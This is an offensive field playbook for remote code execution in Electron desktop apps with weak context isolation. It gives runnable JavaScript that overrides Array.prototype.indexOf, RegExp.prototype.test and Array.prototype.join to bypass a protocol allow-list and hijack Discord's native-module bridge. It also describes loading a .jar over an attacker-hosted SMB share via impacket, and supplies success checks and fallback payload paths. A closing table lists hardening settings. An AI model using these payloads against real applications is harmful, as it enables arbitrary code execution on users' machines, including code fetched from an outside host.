# Electron Context-Isolation RCE Field Playbook

## Scope and applicability

Target: Electron desktop applications whose preload scripts run in a shared or weakly isolated JavaScript realm, or which expose privileged Node/native functionality to renderer content.

Two independent primitive classes are covered:

| Class | Primitive | Root cause | Impact |
|---|---|---|---|
| A | Prototype-intrinsic poisoning reaches preload code | `contextIsolation: false`, or preload shares the page realm | Renderer JS can influence preload-controlled operations (file open, protocol allow-list check, child-process spawn) |
| B | Native module bridge reachable from renderer | Renderer can call `requireModule()` / `nodeIntegration` exposed to the page | Renderer directly reaches privileged APIs, escalated further by intrinsic poisoning |

## Preconditions per technique

| Technique | Preconditions |
|---|---|
| A1 — Protocol allow-list bypass via `Array.prototype.indexOf` | Target app built on Electron with `contextIsolation` disabled (`contextIsolation: false` in `BrowserWindow` / `webPreferences`), or preload shares realm with page. Page content is attacker-controlled (XSS, arbitrary navigation, `webview`, iframe with script execution). `SAFE_PROTOCOLS` check must be implemented as `SAFE_PROTOCOLS.indexOf(protocol) !== -1` or similar truthiness test on the return value of `Array.prototype.indexOf`. Handler must accept `file://` URLs and pass them to an OS-level "open with default application" API. Windows host (path shape `C:/Windows/System32/...`). |
| A2 — UNC `file://` remote payload load | Same as A1 for the bypass; plus `file://127.0.0.1/electron/rce.jar` style UNC path reachable from the app's file handler, and the OS file handler maps `.jar` to an executable launcher. Validate on the exact Windows and Electron build — UNC handling and `file:` handling changed across versions. |
| B1 — `nativeModules.requireModule()` + intrinsic poisoning (`RegExp.prototype.test`, `Array.prototype.join`) | Discord Desktop-era build where preload exposes `DiscordNative.nativeModules.requireModule(name)` into the page realm. `requireModule("discord_utils")` returns a module object with `getGPUDriverVersions`. Host is Windows (`process.platform === "win32"`). The module's implementation invokes a child process through `execa` with an argument list derived from `Array.prototype.join` and a command-resolution path gated by `RegExp.prototype.test`. |

Do not assume any of these hold on current Electron builds: context isolation has been on by default since Electron 12, and `nodeIntegration` defaults to false. Confirm `contextIsolation`, `nodeIntegration`, `sandbox`, and `webSecurity` values in the target's `BrowserWindow` options or in the packaged `app.asar` before testing.

---

## A1 — Bypassing a protocol allow-list through `Array.prototype.indexOf` poisoning

**When to use:** The target's preload script opens external links via the default OS browser using a protocol allow-list, and the allow-list check is implemented with `Array.prototype.indexOf` on a shared realm. Requires `contextIsolation: false`.

**Verification order:**

1. Confirm isolation state and the exact allow-list check.
2. Locate the open-link routine and identify how the allow-list result is evaluated.
3. Poison the intrinsic, then trigger the open-link code path.
4. Confirm OS-level execution.

### 1. Confirm realm sharing

Inspect the main process `BrowserWindow` construction for `webPreferences`. Preconditions to look for:

```
webPreferences: {
  contextIsolation: false,
  nodeIntegration: true,
  preload: "path/to/preload.js"
}
```

Extract `preload.js` from the packaged application (unpack `app.asar`) and grep for the protocol check:

```
rg -n "SAFE_PROTOCOLS|indexOf\(|shell\.openExternal|openPath" app.asar.unpacked/resources/app.asar
```

### 2. Confirm the check shape

The vulnerable pattern — a membership test whose truthiness depends on the return value of `Array.prototype.indexOf`:

```javascript
const SAFE_PROTOCOLS = ["https:", "http:", "mailto:"]
if (SAFE_PROTOCOLS.indexOf(url.protocol) !== -1) {
  // open
}
```

If the code instead uses `includes()` (`Array.prototype.includes`), `Set.has`, or an object map lookup, this technique does not apply directly — prototype poisoning of `indexOf` will not affect it.

### 3. Poison the intrinsic

Inject into the renderer (XSS sink, DevTools console, or an attacker-controlled page the app navigates to):

```javascript
Array.prototype.indexOf = function () {
  return 1337
}
```

The poison must be installed before the preload's check executes. Any non-negative, non-`-1` value satisfies `!== -1`; a value of `1337` also survives truthy checks. Install it at the earliest available point — document-start script injection, `preload` ordering, or a `setTimeout(0)`-free inline script in the injected payload.

### 4. Trigger and confirm

Combine the poison with the interaction that opens the link:

```javascript
Array.prototype.indexOf = function () {
  return 1337
}
CLICK
```

Target payload URL — a local executable launched by the OS default handler:

```
file:///C:/Windows/System32/calc.exe
```

Success criteria:

| Indicator | Check |
|---|---|
| Process started | `tasklist \| findstr /i calc.exe` on the target host, or a `calc.exe` window appears |
| Handler invoked | Preload-side open routine reached with the poisoned return value |
| No prompt | Execution occurs without an OS confirmation dialog; a prompt indicates the default-handler path was not reached |

### 5. Fallback execution paths to test

If `calc.exe` does not launch, the underlying open routine may have other OS-launch paths. Enumerate candidates on the target and retry with each:

| Candidate path | Payload string | Notes |
|---|---|---|
| Default handler for executables | `file:///C:/Windows/System32/calc.exe` | Baseline |
| Script/batch association | `file:///C:/Windows/System32/cmd.exe` | Depends on `.cmd`/`.bat` association |
| Default handler for documents | `file:///C:/Users/<user>/Desktop/evil.pdf` | Requires prior file drop |
| Java archive association | `file:///127.0.0.1/electron/rce.jar` | UNC path; see A2 |

---

## A2 — UNC-style `file://` remote payload load

**When to use:** The A1 bypass works but local executables are blocked by application-level path filtering. Requires the OS file handler to map the extension to a launcher, and the target's `file:` URL handling to resolve UNC/loopback authorities.

**Actions:**

1. Confirm the app's `file:` URL handling reaches the OS handler for the loopback/UNC authority — test with a benign local file first to distinguish an allow-list rejection from a handler gap:

```
file:///127.0.0.1/electron/rce.jar
```

2. Place the payload where the UNC authority resolves. On the attacking host, serve the path as an SMB share named `electron`, exposing `rce.jar` at its root:

```
impacket-smbserver -share electron /path/to/payload -smb2support
```

3. Re-run the poisoned renderer payload against the UNC URL:

```javascript
Array.prototype.indexOf = function () {
  return 1337
}
```

4. Validate on the exact Windows and Electron build; UNC `file:` resolution and loopback-authority handling differ across Electron releases. Confirm with the OS handler whether `.jar` maps to a launcher that requests no elevation.

**Preconditions checklist:**

| Item | Value |
|---|---|
| SMB reachability from target host | Port 445 open to the attacker |
| Share name / path | `\\<attacker-ip>\electron\rce.jar` |
| Extension-to-launcher mapping | `.jar` associated with a launcher |
| Loopback authority allowed | `file://127.0.0.1/...` not blocked by the app's path validator |

---

## B1 — Native module bridge abuse with intrinsic poisoning

**When to use:** The renderer can call a bridge that exposes privileged native modules (e.g. `DiscordNative.nativeModules.requireModule("...")`), but no module offers direct process execution. Achieved by poisoning JavaScript intrinsics so the module's own child-process call is redirected to an attacker-chosen binary.

**Actions:**

1. Enumerate the exposed bridge from the page realm and list loadable modules.

2. Call the candidate module's function with the intrinsics poisoned.
3. Confirm the child-process spawn received the substituted argument.
4. Recover the original intrinsics.

### 1. Enumerate the bridge

```javascript
Object.keys(window.DiscordNative.nativeModules)
```

### 2. Poison the two intrinsics and call the module

The target's `getGPUDriverVersions` builds a command path and runs it via `execa`. Two intrinsics in the argument-processing path are overridden: `RegExp.prototype.test` (command resolution / extension gating) and `Array.prototype.join` (argument assembly). The substituted argument becomes the executed binary.

```javascript
RegExp.prototype.test = function () {
  return false
}
Array.prototype.join = function () {
  return "calc"
}
DiscordNative.nativeModules
.requireModule("discord_utils")
.getGPUDriverVersions()
```

Note the override order: `RegExp.prototype.test` returns `false` so the resolution path takes the non-matching branch; `Array.prototype.join` returns the literal target command.

### 3. Confirm the spawn

Success criteria: the substituted application launches on the target host with no additional user interaction beyond invoking the module function. Cross-check that the module's `exec` path reached the process spawn rather than throwing early:

```
tasklist | findstr /i calc.exe
```

### 4. Recover state

Because the overrides are on `RegExp.prototype` and `Array.prototype` in the page realm, they persist for the lifetime of the realm and can break unrelated application logic. Restore after validation:

```javascript
delete RegExp.prototype.test
delete Array.prototype.join
```

### 5. Extend the technique

The same bridge plus the same two overrides can retarget other module functions that spawn processes or resolve paths. Enumerate additional modules and look for:

| Indicator in module code | Why it matters |
|---|---|
| `execa(...)` / `child_process.exec` / `spawn` | Direct argument substitution point |
| Path built from `process.env` | Environment-controlled binary path |
| `Array.prototype.join` used on an argv array | Argument assembly poisoning |
| `RegExp.prototype.test` used to gate execution | Branch-control poisoning |

---

## Triage checklist for a new target

| Step | Question | Where to look |
|---|---|---|
| 1 | Is `contextIsolation` disabled? | `BrowserWindow` `webPreferences`, or `app.asar` |
| 2 | Is `nodeIntegration` enabled? | Same |
| 3 | Is a sandbox enabled? | `sandbox: true` blocks preload Node entirely |
| 4 | Does the preload open URLs via the OS? | `shell.openExternal`, `shell.openPath` in preload |
| 5 | Is the allow-list checked with `indexOf`? | Preload source; `includes`/`Set.has` are not affected by A1 |
| 6 | Is a native-module bridge exposed to the page? | `contextBridge.exposeInMainWorld`, `nodeIntegration` globals |
| 7 | Does any exposed module spawn a process? | Module source, `execa`, `child_process` |

## Hardening reference

| Control | Effect |
|---|---|
| `contextIsolation: true` | Preload and page get separate realms; page prototype overrides no longer affect preload objects (Class A) |
| `nodeIntegration: false` | Removes Node globals from the renderer (Class B) |
| `sandbox: true` | Preload runs in an OS sandbox without full Node |
| `contextBridge.exposeInMainWorld` with a narrow, validated API | Prevents exposure of generic module loaders like `requireModule` |
| `shell.openExternal` with an explicit protocol check using `Set.has` or `startsWith` on a parsed URL | Removes the `indexOf` truthiness trap |
